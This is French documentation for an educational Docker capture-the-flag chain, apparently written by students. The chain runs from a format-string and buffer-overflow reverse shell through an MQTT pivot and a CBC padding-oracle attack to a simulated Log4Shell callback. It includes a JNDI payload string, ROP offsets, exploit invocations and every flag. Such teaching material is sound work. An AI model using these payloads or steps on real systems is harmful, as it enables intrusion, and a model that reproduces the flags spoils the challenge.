# BatiRenov CTF — Documentation complète

## 1. Présentation générale

BatiRenov CTF est une chaîne de quatre épreuves dans laquelle le joueur
compromet progressivement une infrastructure fictive de bâtiment connecté.
Chaque épreuve fournit l'artefact nécessaire à l'épreuve suivante :

1. Exploitation mémoire du serveur DNS pour obtenir un shell distant.
2. Utilisation du shell pour rejoindre le réseau interne MQTT et récupérer
   le flag 2 ainsi qu'un ciphertext (sans clé HS256).
3. Déchiffrement du ciphertext avec une attaque de padding oracle et obtention
   d'un JWT administrateur.
4. Utilisation du JWT pour atteindre le chatbot administrateur et déclencher
   un callback DNS hors bande contenant le quatrième flag.

Le scénario est conçu pour enseigner une progression réaliste :

- exploitation de système ;
- pivot réseau ;
- interceptions ou échanges MQTT ;
- cryptographie applicative ;
- JWT ;
- HTTP administrateur ;
- Log4Shell/OOB ;
- exploitation et exfiltration de preuves.

## 2. Objectif pédagogique

Le challenge met en relation plusieurs compétences rarement proposées ensemble
dans une seule chaîne :

- lecture et exploitation d'un format string ;
- compréhension d'un buffer overflow ;
- contournement pratique d'un stack canary ;
- exploitation PIE ;
- utilisation d'un gadget ROP ;
- appel à `system@plt` ;
- reverse shell ;
- pivot vers un réseau Docker non publié ;
- authentification MQTT ;
- analyse d'un topic retenu ;
- AES-CBC ;
- PKCS#7 ;
- padding oracle ;
- JWT HS256 ;
- contrôle d'accès HTTP ;
- vulnérabilité Java Log4j/JNDI ;
- preuve hors bande par callback DNS.

## 3. Architecture globale

### 3.1 Réseaux Docker

Deux réseaux bridged sont utilisés :

| Réseau | Sous-réseau | Usage |
|---|---|---|
| `dmz_net` | `172.32.0.0/24` | Zone exposée au joueur |
| `telecom_net` | `172.33.0.0/24` | Services internes MQTT et crypto |

Les adresses fixes sont :

| Conteneur | Réseau | Adresse |
|---|---|---|
| `bastion` | `dmz_net` | `172.32.0.10` |
| `dns-server` | `dmz_net` | `172.32.0.20` |
| `dns-server` | `telecom_net` | `172.33.0.20` |
| `web-admin` | `dmz_net` | `172.32.0.30` |
| `mqtt-broker` | `telecom_net` | `172.33.0.30` |
| `crypto-oracle` | `telecom_net` | `172.33.0.40` |

La séparation réseau est importante : `telecom_net` n'est pas publié sur l'hôte
et le bastion ne peut pas y accéder directement. Le seul pivot prévu est le
serveur DNS dual-homed. Son second interface lui donne accès à
`telecom_net`.

### 3.2 Services Docker

#### Bastion

Le bastion est une machine Ubuntu 22.04 optionnelle démarrée avec le profil
Docker `player-access`.

Elle contient notamment :

- OpenSSH ;
- Python ;
- GDB ;
- Binutils ;
- Nmap ;
- Netcat ;
- Tcpdump ;
- Curl.

Il constitue l'un des points d'entrée possibles pour le joueur. Il n'a aucun
flag. Son port SSH est publié sur `18122`.

#### DNS vulnérable

Le conteneur `dns-server` contient :

- Ubuntu 22.04 ;
- GCC ;
- le binaire PIE `vuln_dns_server` ;
- Python ;
- Mosquitto clients ;
- Netcat ;
- Tcpdump ;
- GDB ;
- le mot de passe MQTT ;
- le flag de l'épreuve 1.

Le service écoute sur UDP/53. Il est situé sur les deux réseaux Docker.

#### Broker MQTT

Le conteneur `mqtt-broker` utilise Eclipse Mosquitto 2.0. Il impose :

- `allow_anonymous false` ;
- un fichier de mots de passe ;
- l'utilisateur `analyste`.

Un provisioner Python se connecte à Mosquitto et publie périodiquement :

- le flag de l'épreuve 2 ;
- le ciphertext AES-CBC produit une seule fois par `crypto-oracle` ;
- un identifiant d'équipement ;
- des indications techniques ;
- du bruit sur les autres topics.

La clé HS256 n'est pas publiée et est distincte du mot de passe MQTT.
`crypto-oracle` écrit le ciphertext dans un volume Docker que le provisioner
monte en lecture seule ; ce volume n'est pas monté dans le pivot joueur.

Le topic principal est `telecom/provisioning`.

#### Oracle crypto

Le conteneur `crypto-oracle` est une application Flask accessible sur
`telecom_net:5000`.

Il expose :

- `GET /` : documentation minimale ;
- `POST /decrypt` : réponse selon la validité du padding PKCS#7.

L'endpoint accepte un base64 représentant `IV || ciphertext`.

#### Web admin

Le conteneur `web-admin` combine :

- une façade Flask ;
- une interface de chatbot ;
- un service Java sur `localhost:9000` ;
- Log4j 2.14.1 ;
- un mécanisme pédagogique de callback OOB.

Le port HTTP est publié sur `18180`.

## 4. Déroulé attendu de la partie

### 4.1 Entrée dans le jeu

Le joueur reçoit au minimum l'une des informations suivantes :

- les identifiants du bastion ;
- l'adresse du web admin ;
- les ports publiés.

Une méthode normale consiste à se connecter au bastion :

```bash
ssh -p 18122 analyste@localhost
```

Sur le bastion, le joueur découvre :

- le DNS vulnérable sur `172.32.0.20:53/udp` ;
- le web admin sur `172.32.0.30:80/tcp` ;
- les outils nécessaires à l'analyse réseau et à l'exploit.

### 4.2 Épreuve 1 — DNS pwn

#### Vulnérabilité format string

Le serveur construit sa réponse avec :

```c
sprintf(out_buf + out_len, response);
```

Cette utilisation permet au joueur d'envoyer des spécificateurs comme
`%1$p`, `%2$p` ou `%3$p`.

Le binaire fournit volontairement trois informations utiles :

- `%1$p` : adresse de la fonction `process_dns_packet` dans l'espace PIE ;
- `%2$p` : stack canary ;
- `%3$p` : adresse du buffer reçu dans la pile.

Cette simplification permet au joueur d'étudier le principe d'un format
string, d'un canary, d'un PIE leak et d'une adresse de buffer sans dépendre
de valeurs non reproductibles.

Les offsets intégrés dans l'exploit de référence sont :

| Élément | Offset |
|---|---|
| `process_dns_packet` | `0x12d5` |
| `pop rdi; ret` | `0x12bc` |
| `system@plt` | `0x1130` |
| Gadget `ret` | `0x101a` |

#### Vulnérabilité buffer overflow

Après la réponse format string, le serveur exécute :

```c
memcpy(buffer, response, len);
```

La variable `buffer` contient 64 octets tandis que la réponse peut venir
d'un datagramme UDP plus grand. Cette absence de borne permet
l'écrasement du frame après les positions prévues :

1. zones de remplissage ;
2. canary ;
3. saved RBP ;
4. chaîne ROP ;
5. adresse de commande ;
6. commande shell.

Le script `finder.py` recherche les trois positions utiles. Le script
`exploit.py` :

1. vide les anciennes réponses UDP ;
2. récupère l'adresse PIE ;
3. récupère le canary ;
4. récupère l'adresse du buffer ;
5. calcule la base PIE ;
6. construit la chaîne ROP ;
7. place une commande reverse shell après la chaîne ;
8. envoie le payload UDP.

L'appel inverse prévu utilise `/dev/tcp` ou Bash.

#### Résultat attendu

Le joueur obtient un shell root sur `dns-server` et vérifie :

```bash
cat /flag.txt
```

Il découvre également :

```bash
cat /home/analyste/.mqtt_pass
```

Le premier flag est :

```text
ENSEIRB{dns_pwn_sh3ll_0bt41n3d}
```

Le mot de passe MQTT est un artefact de pivot, pas le deuxième flag.

### 4.3 Épreuve 2 — MQTT et fuite de provisioning

Une fois sur `dns-server`, le joueur accède au sous-réseau interne avec
Mosquitto.

La commande naturelle est :

```bash
mosquitto_sub \
  -h mqtt-broker \
  -u analyste \
  -P "$(cat /home/analyste/.mqtt_pass)" \
  -t 'telecom/provisioning' \
  -v
```

Le payload contient :

- `device` ;
- `ciphertext` ;
- `nonce_hint` ;
- `flag` (valeur de `FLAG_EPREUVE2`).

Le provisioner publie aussi des faux topics pour rendre une recherche
directe moins triviale. Le ciphertext est le produit d'un vrai JWT HS256
administrateur chiffré en AES-CBC.

Le joueur conserve :

- `ciphertext`.

La clé HS256 n'est pas publiée et est distincte du mot de passe MQTT. Le
JWT chiffré est créé une seule fois au démarrage de `crypto-oracle`, qui
l'écrit dans un volume monté en lecture seule par le provisioner. Le deuxième
flag est fourni directement dans le payload MQTT.

Pour ce challenge, le flag est :

```text
ENSEIRB{mqtt_pr0v1s10n1ng_l34k}
```

### 4.4 Épreuve 3 — Padding oracle AES-CBC

Le joueur accède ensuite à :

```text
http://crypto-oracle:5000
```

Le `ciphertext` reçu contient :

```text
IV (16 octets) || ciphertext AES-CBC
```

L'attaque attendue est :

1. Découper le flux en blocs de 16 octets.
2. Envoyer une version fabriquée à `/decrypt`.
3. Modifier un octet de chaque bloc.
4. Déduire la validité du PKCS#7.
5. Reconstruire le bloc intermédiaire.
6. XORer avec le bloc précédent.
7. Répéter pour chaque bloc.
8. Retirer le dernier padding.

Pour un bloc cible `C_i`, l'algorithme teste les valeurs modifiées du
bloc précédent fabriqué jusqu'à obtenir HTTP 200. Après avoir trouvé
le byte intermédiaire, il calcule :

```text
plaintext_i = intermediate_i XOR previous_i
```

Le script `padbuster.py` contient cette attaque. Il doit être exécuté avec
la chaîne base64 extraite du MQTT.

Le plaintext doit être un JWT signé HS256 contenant :

```json
{
  "role": "admin",
  "sub": "access-controller-01"
}
```

Le JWT est signé avec la clé partagée par `crypto-oracle` et `web-admin`,
distincte du mot de passe MQTT et jamais envoyée au provisioner.

Après déchiffrement valide, l'oracle renvoie :

- le plaintext base64 ;
- le troisième flag.

Le troisième flag est :

```text
ENSEIRB{cbc_p4dd1ng_0r4cl3_m4st3r}
```

### 4.5 Épreuve 4 — JWT admin et callback OOB

Le joueur utilise le JWT déchiffré et signé pour accéder au web admin depuis
le bastion ou directement depuis son poste si le port est publié.

#### Login

`POST /login` ne délivre volontairement qu'un JWT avec :

```json
{
  "role": "user"
}
```

La route d'authentification ne constitue donc pas une issue pour devenir
administrateur. L'accès admin ne peut être obtenu qu'avec le JWT récupéré
via la chaîne MQTT/CBC.

Les endpoints protégés vérifient :

- présence d'un header `Authorization: Bearer <jwt>` ;
- signature HS256 ;
- clé secrète ;
- claim `role=admin`.

#### Chatbot

Le JWT admin permet :

- `GET /admin/dashboard` ;
- `GET /admin/chatbot` ;
- `POST /admin/chatbot`.

Le chatbot transmet le champ `message` à un service Java local sur
`127.0.0.1:9000/log`.

#### Log4Shell

Le service Java est compilé avec :

- Java 17 ;
- Log4j API/Core 2.14.1 ;
- Maven Shade.

Le payload attendu contient une chaîne JNDI, par exemple :

```text
${jndi:dns://probe/dns-server}
```

Dans un modèle réel, cette chaîne pourrait déclencher une recherche JNDI
LDAP/DNS. Dans ce challenge, le service Java :

1. détecte le schéma JNDI ;
2. résout le nom d'hôte OOB ;
3. construit un label contenant le flag ;
4. envoie un datagramme UDP sur le port 53 du DNS.

Le label OOB est construit comme une chaîne DNS lisible :

```text
enseirbl0g4sh3ll-00b-b00m3r4ng.dns-server
```

Le payload peut être envoyé via le script de référence :

```bash
python3 log4shell.py \
  http://localhost:18180 \
  '<JWT_ADMIN>' \
  172.32.0.20
```

Un listener ou `tcpdump` sur `dns-server` permet d'observer le callback.

Le quatrième flag est :

```text
ENSEIRB{l0g4sh3ll_00b_b00m3r4ng}
```

## 5. Pipeline complète attendue

La résolution en chaîne peut être représentée ainsi :

```text
[Bastion]
  |
  | SSH / accès DMZ
  v
[DNS vulnérable]
  |
  | format string + buffer overflow
  v
[Reverse shell root]
  |
  | lecture /flag.txt
  | lecture /home/analyste/.mqtt_pass
  v
[MQTT broker 172.33.0.30:1883]
  |
  | topic telecom/provisioning
  v
[Flag 2 + ciphertext AES-CBC]
  |
  | padding oracle
  v
[Crypto oracle 172.33.0.40:5000]
  |
  | JWT admin déchiffré
  v
[Web admin 172.32.0.30:80]
  |
  | JWT admin dans Authorization
  v
[Chatbot administrateur]
  |
  | JNDI détecté
  v
[Callback UDP vers DNS]
  |
  v
[Flag 4]
```

La chaîne peut être résumée avec quatre artefacts principaux :

| Étape | Entrée | Action | Sortie |
|---|---|---|---|
| 1 | Datagramme UDP vers DNS | Format string + BoF | Shell root |
| 2 | Mot de passe MQTT | Souscription MQTT | Flag 2 + ciphertext |
| 3 | Ciphertext AES-CBC | Padding oracle | JWT admin + flag |
| 4 | JWT admin | Chatbot Log4j | Callback + flag |

## 6. Outils mis en oeuvre

### 6.1 Infrastructure

- Docker ;
- Docker Compose ;
- Linux bridged networks ;
- profils Compose ;
- variables d'environnement ;
- scripts d'entrée de conteneur ;
- ports hôte optionnels.

### 6.2 Épreuve 1

- GCC ;
- Ubuntu 22.04 ;
- ELF PIE ;
- Stack protector ;
- GDB ;
- ObjDump ;
- Netcat ;
- Python ;
- UDP sockets ;
- format string ;
- ROP ;
- `/dev/tcp`.

### 6.3 Épreuve 2

- Eclipse Mosquitto ;
- Mosquitto clients ;
- MQTT 3.1.1 ;
- Paho MQTT ;
- Python ;
- PyJWT ;
- Cryptography ;
- AES-CBC ;
- retenue MQTT.

### 6.4 Épreuve 3

- Flask ;
- Python 3.12 ;
- Cryptography ;
- PyJWT ;
- HTTP JSON ;
- AES-CBC ;
- PKCS#7 ;
- padding oracle ;
- script Python de reconstruction.

### 6.5 Épreuve 4

- Flask ;
- PyJWT ;
- Requests ;
- Java 17 ;
- Maven ;
- Log4j 2.14.1 ;
- HttpServer Java ;
- UDP socket ;
- Tcpdump ;
- DNS/UDP OOB.

## 7. Fichiers importants

| Fichier | Rôle |
|---|---|
| `docker-compose.yml` | Déploiement global |
| `.env.example` | Flags, clés, comptes et ports |
| `epreuve1_pwn/files/vuln_dns_server.c` | Binaire DNS vulnérable |
| `epreuve1_pwn/solution/finder.py` | Recherche des leaks |
| `epreuve1_pwn/solution/exploit.py` | Exploit ret2system |
| `epreuve2_mitm/files/provisioner.py` | Génération du JWT/Ciphertext |
| `epreuve2_mitm/files/mosquitto.conf` | Authentification MQTT |
| `epreuve3_crypto/files/oracle.py` | Oracle padding |
| `epreuve3_crypto/solution/padbuster.py` | Attaque CBC |
| `epreuve4_web_rce/files/app.py` | Flask admin |
| `epreuve4_web_rce/files/log4j/LogProcessor.java` | Service Java/Callback |
| `epreuve4_web_rce/solution/log4shell.py` | Injection de référence |
| `init.sh` | Reconstruction complète du projet |

## 8. Déploiement

### 8.1 Préparation

```bash
cd ret2win-avance
cp .env.example .env
```

Les variables doivent être vérifiées avant démarrage.

### 8.2 Build

```bash
docker compose build
```

### 8.3 Démarrage complet

```bash
docker compose --profile player-access up -d
```

### 8.4 Arrêt

```bash
docker compose down -v --remove-orphans
```

### 8.5 Reconstruction depuis `init.sh`

Dans un dossier vide :

```bash
cp init.sh /chemin/dossier-vide/
cd /chemin/dossier-vide
chmod +x init.sh
./init.sh
```

Le script ne recrée ni le `.env` ni les caches Python.

## 9. Ports accessibles

| Service | Port hôte | Port conteneur |
|---|---|---|
| Bastion SSH | `18122` | `22` |
| Web admin | `18180` | `80` |
| DNS UDP | `15453` | `53/udp` |

Les ports du broker MQTT, du service crypto et du service Java ne sont pas
publiés sur l'hôte. Ils ne sont accessibles que depuis les réseaux Docker
prévus.

## 10. Flags

| Épreuve | Flag |
|---|---|
| 1 | `ENSEIRB{dns_pwn_sh3ll_0bt41n3d}` |
| 2 | `ENSEIRB{mqtt_pr0v1s10n1ng_l34k}` |
| 3 | `ENSEIRB{cbc_p4dd1ng_0r4cl3_m4st3r}` |
| 4 | `ENSEIRB{l0g4sh3ll_00b_b00m3r4ng}` |

Le mot de passe MQTT n'est pas un flag de scoring :

```text
ENSEIRB{mqtt_br0k3r_p4ss_2026}
```

## 11. Validation effectuée

Cette section décrit les contrôles à exécuter avant soutenance. Les éléments
ci-dessous ne doivent être cochés comme validés qu'après conservation d'une
sortie de commande ou d'une capture correspondante :

- [x] build Docker propre et sans cache ;
- [x] syntaxe Bash/Python/Compose validée ;
- [x] offsets PIE, gadget `pop rdi; ret`, `system@plt` et gadget `ret`
  vérifiés sur le `vuln_dns_server` effectivement construit ;
- [x] les trois leaks `LEAK1`, `LEAK2`, `LEAK3` fonctionnels ;
- [x] reverse shell ret2system interactif obtenu ;
- [x] `/flag.txt` et `.mqtt_pass` accessibles et cohérents avec l'environnement ;
- [x] MQTT authentifié et ciphertext publié ;
- [x] flag 2 et ciphertext MQTT récupérés, sans exposition de la clé HS256 ;
- [x] oracle padding répondant avec HTTP 200/400 ;
- [x] JWT admin récupéré par l'attaque de padding oracle ;
- [x] `/login` ne donnant que le rôle `user` ;
- [x] `/admin/dashboard` acceptant le JWT admin et refusant le JWT user ;
- [x] chatbot admin répondant ;
- [x] datagramme UDP simulé déclenché avec le label flag ;
- [x] preuve locale `/tmp/oob.log` contenant
  `enseirbl0g4sh3ll-00b-b00m3r4ng.dns-server`.

Commande de reprise recommandée :

```bash
docker compose down -v --remove-orphans
docker compose build --no-cache
docker compose --profile player-access up -d
docker compose ps
```

## 12. Limites de sécurité pédagogique

Le challenge utilise volontairement des simplifications.

### 12.1 Log4Shell

Le service Java contient Log4j 2.14.1, mais le callback n'est pas une
exploitation LDAP complète avec chargement de classe. Il détecte le schéma
JNDI et produit un datagramme UDP vers le DNS.

Cette limitation est expliquée par les objectifs pédagogiques :

- rendre le callback observable ;
- éviter une infrastructure malveillante LDAP complexe ;
- permettre une validation réseau déterministe ;
- conserver une facilité de démonstration en présentation.

Le documentateur doit donc présenter cette épreuve comme une simulation
pratique du mécanisme JNDI/OOB, pas comme un serveur Log4Shell complet.

### 12.2 Format string

Les valeurs canary, buffer et PIE sont volontairement exposées par
extra-arguments de `sprintf`. Cette exposition sert une problématique
pédagogique et évite les variations dynamiques trop difficiles à tester
dans un environnement Docker collectif.

### 12.3 Conteneur privilégié

Le DNS possède `SYS_PTRACE` pour permettre GDB. Cette capacité est utile
à la démonstration mais ne doit pas être nécessaire au joueur standard.

## 13. Dépannage

### Docker indique un chevauchement de réseau

Changer les sous-réseaux dans `docker-compose.yml` et mettre à jour
`docs/ARCHITECTURE.md`.

### Le DNS quitte sur SIGSEGV

L'entrypoint redémarre automatiquement le binaire après un crash.

### MQTT refuse la connexion

Vérifier :

- `MQTT_PASSWORD` dans `.env` ;
- fichier `/mosquitto/config/passwd` ;
- `allow_anonymous false` ;
- `mosquitto_sub -h mqtt-broker`.

### L'oracle renvoie toujours du padding invalide

Vérifier :

- que les blocs sont correctement séparés ;
- que chaque paquet envoyé contient `16 + N` octets ;
- que l'IV initial est conservé ;
- que les octets modifiés sont calculés en hexadécimal ;
- que le padding PKCS#7 est testé entièrement.

### Le web refuse l'accès admin

Vérifier :

- que le JWT contient `role=admin` ;
- que la clé JWT est partagée entre `crypto-oracle` et `web-admin`, et
  distincte de `MQTT_PASSWORD` ;
- que le header commence exactement par `Bearer ` ;
- que `/login` n'a pas été utilisée pour obtenir le JWT administrateur.

### Aucun callback UDP n'est visible

Vérifier :

- que le DNS écoute sur UDP/53 ;
- que `OOB_HOST=dns-server` ;
- que le web peut résoudre `dns-server` ;
- que le service Java a démarré ;
- que `tcpdump -ni eth0 udp port 53` est actif.

## 14. Synthèse

BatiRenov CTF est une chaîne Docker multi-réseaux où une compromission
mémoire donne accès à un réseau interne, puis où une fuite MQTT fournit
les éléments d'une attaque cryptographique, puis où le JWT déchiffré ouvre
une surface web vulnérable. Le dernier flag exige une preuve hors bande.

Le projet démontre une chaîne complète, reproductible et interconnectée
de systèmes de sécurité offensive dans un environnement isolé.

